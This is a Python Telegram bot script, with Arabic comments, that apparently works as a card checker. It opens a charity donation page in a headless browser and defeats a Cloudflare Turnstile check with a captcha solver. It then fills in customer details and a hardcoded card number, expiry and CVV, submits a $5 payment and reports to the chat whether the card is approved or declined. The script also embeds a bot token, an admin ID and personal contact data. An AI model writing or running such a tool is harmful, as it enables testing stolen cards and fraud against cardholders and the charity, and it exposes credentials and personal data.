import asyncio
import os
import time
from patchright.async_api import async_playwright
from playwright_captcha import CaptchaType, ClickSolver, FrameworkType
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

BOT_TOKEN = '7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80'
ADMIN_ID = 6843321125

DONATE_URL = "https://donate.givedirect.org/?cid=16058"
CARD_NUMBER = "5104040287872188"
CARD_EXPIRY = "12/27"
CARD_CVV = "951"

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro65@gmail.com",
    "address": "W245",
    "city": "California",
    "zip": "90011",
    "phone": "(201) 364-4558",
    "state": "CA",
    "country": "USA",
}

async def send_error_to_admin(bot, error_text, screenshot_path=None):
    try:
        await bot.send_message(
            chat_id=ADMIN_ID,
            text=f"❌ <b>Error Occurred</b>\n\n<code>{error_text[:1000]}</code>",
            parse_mode='HTML'
        )
        if screenshot_path and os.path.exists(screenshot_path):
            with open(screenshot_path, 'rb') as photo:
                await bot.send_photo(chat_id=ADMIN_ID, photo=photo, caption="📸 Screenshot of Error")
            os.remove(screenshot_path)
    except Exception as e:
        print(f"Failed to send error to admin: {e}")

async def process_payment(bot, chat_id):
    async with async_playwright() as p:
        browser = None
        page = None
        try:
            browser = await p.chromium.launch(headless=True)
            context = await browser.new_context(
                user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                viewport={"width": 412, "height": 915},
                locale="en-US",
            )
            page = await context.new_page()

            # 1. فتح الصفحة وحل Cloudflare
            await bot.send_message(chat_id, "🌐 Opening donation page...")
            async with ClickSolver(framework=FrameworkType.PATCHRIGHT, page=page) as solver:
                await page.goto(DONATE_URL, wait_until="domcontentloaded", timeout=60000)
                await bot.send_message(chat_id, "🛡️ Solving Cloudflare...")
                try:
                    await solver.solve_captcha(
                        captcha_container=page,
                        captcha_type=CaptchaType.CLOUDFLARE_TURNSTILE
                    )
                    await bot.send_message(chat_id, "✅ Cloudflare solved!")
                except Exception as e:
                    await bot.send_message(chat_id, f"⚠️ Cloudflare failed: {e}")

            await bot.send_message(chat_id, "⏳ Waiting for page to settle...")
            await page.wait_for_timeout(5000)

            # 2. ملء الفورم (باستخدام الـ name attributes الصح)
            await bot.send_message(chat_id, "📝 Filling form...")
            
            # الاسم الأول
            await page.locator('input[name="firstname"]').first.fill(CUSTOMER["first_name"], timeout=5000)
            await bot.send_message(chat_id, "✅ First name filled")
            
            # الاسم الأخير
            await page.locator('input[name="lastname"]').first.fill(CUSTOMER["last_name"], timeout=5000)
            await bot.send_message(chat_id, "✅ Last name filled")
            
            # الإيميل
            await page.locator('input[name="email"]').first.fill(CUSTOMER["email"], timeout=5000)
            await bot.send_message(chat_id, "✅ Email filled")
            
            # التليفون
            await page.locator('input[name="phone"]').first.fill(CUSTOMER["phone"], timeout=5000)
            await bot.send_message(chat_id, "✅ Phone filled")
            
            # العنوان 1
            await page.locator('input[name="add1"]').first.fill(CUSTOMER["address"], timeout=5000)
            await bot.send_message(chat_id, "✅ Address filled")
            
            # المدينة
            await page.locator('input[name="city"]').first.fill(CUSTOMER["city"], timeout=5000)
            await bot.send_message(chat_id, "✅ City filled")
            
            # الرمز البريدي
            await page.locator('input[name="zip"]').first.fill(CUSTOMER["zip"], timeout=5000)
            await bot.send_message(chat_id, "✅ Zip filled")
            
            # الدولة (select)
            try:
                await page.locator('select[name="country"]').first.select_option(label="United States", timeout=5000)
                await bot.send_message(chat_id, "✅ Country selected")
            except:
                try:
                    await page.locator('select[name="country"]').first.select_option("USA", timeout=5000)
                    await bot.send_message(chat_id, "✅ Country selected")
                except:
                    pass
            
            # الولاية (select)
            try:
                await page.locator('select[name="state"]').first.select_option("CA", timeout=5000)
                await bot.send_message(chat_id, "✅ State selected")
            except:
                try:
                    await page.locator('select[name="statelist"]').first.select_option("CA", timeout=5000)
                except:
                    pass

            await bot.send_message(chat_id, "✅ Form filled completely")

            # 3. اختيار "Credit Card" (بعد ملء الفورم)
            await bot.send_message(chat_id, "💳 Selecting Credit Card...")
            
            # دور على عنصر "Credit Card" في قسم Payment
            try:
                # ممكن يكون input[type="radio"] أو زرار أو div
                credit_card_option = page.locator('input[type="radio"][value*="card" i]').first
                if await credit_card_option.count() > 0:
                    await credit_card_option.click(timeout=5000)
                    await bot.send_message(chat_id, "✅ Credit Card radio clicked")
                else:
                    # جرب أي عنصر فيه كلمة Credit Card
                    await page.locator('text="Credit Card"').first.click(timeout=5000)
                    await bot.send_message(chat_id, "✅ Credit Card text clicked")
            except Exception as e:
                await bot.send_message(chat_id, f"⚠️ Credit Card click failed: {e}, trying JS...")
                try:
                    await page.evaluate("""
                        const radios = document.querySelectorAll('input[type="radio"]');
                        for (let r of radios) {
                            if (r.value.toLowerCase().includes('card') || (r.parentElement && r.parentElement.textContent.toLowerCase().includes('credit card'))) {
                                r.click();
                                r.checked = true;
                                r.dispatchEvent(new Event('change', { bubbles: true }));
                            }
                        }
                    """)
                    await bot.send_message(chat_id, "✅ Credit Card clicked via JS")
                except:
                    pass

            # 4. استنى شوية عشان PayFields يتحمل
            await bot.send_message(chat_id, "⏳ Waiting for PayFields to load...")
            await page.wait_for_timeout(5000)

            # 5. دور على الـ iframe بتاع PayFields
            await bot.send_message(chat_id, "🔍 Looking for PayFields iframe...")
            payfields_frame = None
            for i in range(30):
                for frame in page.frames:
                    if "payrix" in frame.url.lower() or "payfields" in frame.url.lower():
                        payfields_frame = frame
                        break
                if payfields_frame:
                    await bot.send_message(chat_id, f"✅ PayFields iframe found after {i+1}s")
                    break
                await page.wait_for_timeout(1000)
            
            if not payfields_frame:
                await bot.send_message(chat_id, "⚠️ No PayFields iframe, checking main page...")
                await page.screenshot(path="no_iframe.png", full_page=True)
                raise Exception("PayFields iframe not found after 30 seconds")

            # 6. املأ الكارت جوه الـ iframe
            await bot.send_message(chat_id, "💳 Filling card...")
            
            try:
                # رقم الكارت
                card_number_input = payfields_frame.locator('#number').first
                await card_number_input.wait_for(state='visible', timeout=10000)
                await card_number_input.click()
                await page.keyboard.type(CARD_NUMBER, delay=50)
                await page.wait_for_timeout(500)
                await bot.send_message(chat_id, "✅ Card number filled")
                
                # تاريخ الانتهاء
                expiry_input = payfields_frame.locator('#expiration').first
                await expiry_input.click()
                await page.keyboard.type(CARD_EXPIRY.replace("/", ""), delay=50)
                await page.wait_for_timeout(500)
                await bot.send_message(chat_id, "✅ Expiry filled")
                
                # CVV
                cvv_input = payfields_frame.locator('#cvv').first
                await cvv_input.click()
                await page.keyboard.type(CARD_CVV, delay=50)
                await page.wait_for_timeout(500)
                await bot.send_message(chat_id, "✅ CVV filled")
                
            except Exception as e:
                await bot.send_message(chat_id, f"❌ Error filling card: {e}")
                await page.screenshot(path="card_error.png", full_page=True)
                raise

            await bot.send_message(chat_id, "✅ Card filled successfully")
            await page.wait_for_timeout(2000)

            # 7. الضغط على Submit
            await bot.send_message(chat_id, "🚀 Clicking Submit...")
            submit_btn = page.locator('button:has-text("Submit"), input[type="submit"], button[type="submit"], #submit').first
            if await submit_btn.count() > 0:
                await submit_btn.click()
                await bot.send_message(chat_id, "✅ Submit clicked")
            else:
                await bot.send_message(chat_id, "❌ Submit button not found!")

            # 8. انتظار الرد
            await bot.send_message(chat_id, "⏳ Waiting for response...")
            await page.wait_for_timeout(15000)

            # 9. قراءة الرد
            page_text = await page.inner_text("body")
            
            if "Insufficient funds" in page_text:
                result = "❌ DECLINED - INSUFFICIENT FUNDS"
            elif "Declined" in page_text:
                result = "❌ DECLINED"
            elif "Approved" in page_text or "Thank you" in page_text:
                result = "✅ APPROVED"
            elif "Connection Issue" in page_text:
                result = "⚠️ CONNECTION ISSUE - Payment processor not responding"
            else:
                result = "⚠️ UNKNOWN"

            # 10. اسكرين شوت
            screenshot_path = f"result_{int(time.time())}.png"
            await page.screenshot(path=screenshot_path, full_page=True)

            # 11. بعت النتيجة
            await bot.send_message(
                chat_id,
                f"📊 <b>Result:</b> {result}\n\n"
                f"📄 <b>Response:</b>\n<code>{page_text[:1500]}</code>",
                parse_mode='HTML'
            )
            with open(screenshot_path, 'rb') as photo:
                await bot.send_photo(chat_id=chat_id, photo=photo, caption="📸 Screenshot")
            os.remove(screenshot_path)

        except Exception as e:
            error_msg = str(e)
            print(f"❌ Error: {error_msg}")
            
            screenshot_path = None
            if page:
                try:
                    screenshot_path = f"error_{int(time.time())}.png"
                    await page.screenshot(path=screenshot_path, full_page=True)
                except:
                    pass
            
            await send_error_to_admin(bot, error_msg, screenshot_path)
            
            try:
                await bot.send_message(
                    chat_id,
                    f"❌ <b>Operation Failed</b>\n\n<code>{error_msg[:500]}</code>",
                    parse_mode='HTML'
                )
            except:
                pass
        finally:
            if browser:
                await browser.close()

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        f"👋 Welcome!\n\n"
        f"🚀 Use /gd to run a test payment on GiveDirect.\n"
        f"💰 Amount: $5.00\n"
        f"💳 Card: {CARD_NUMBER[:6]}****",
        parse_mode='HTML'
    )

async def gd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🚀 Starting GiveDirect test...\n⏱️ This will take about 60 seconds.",
        parse_mode='HTML'
    )
    await process_payment(context.bot, update.effective_chat.id)

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.error:
        await send_error_to_admin(context.bot, str(context.error))

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("gd", gd_command))
    app.add_error_handler(error_handler)
    print("🚀 Bot is running...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
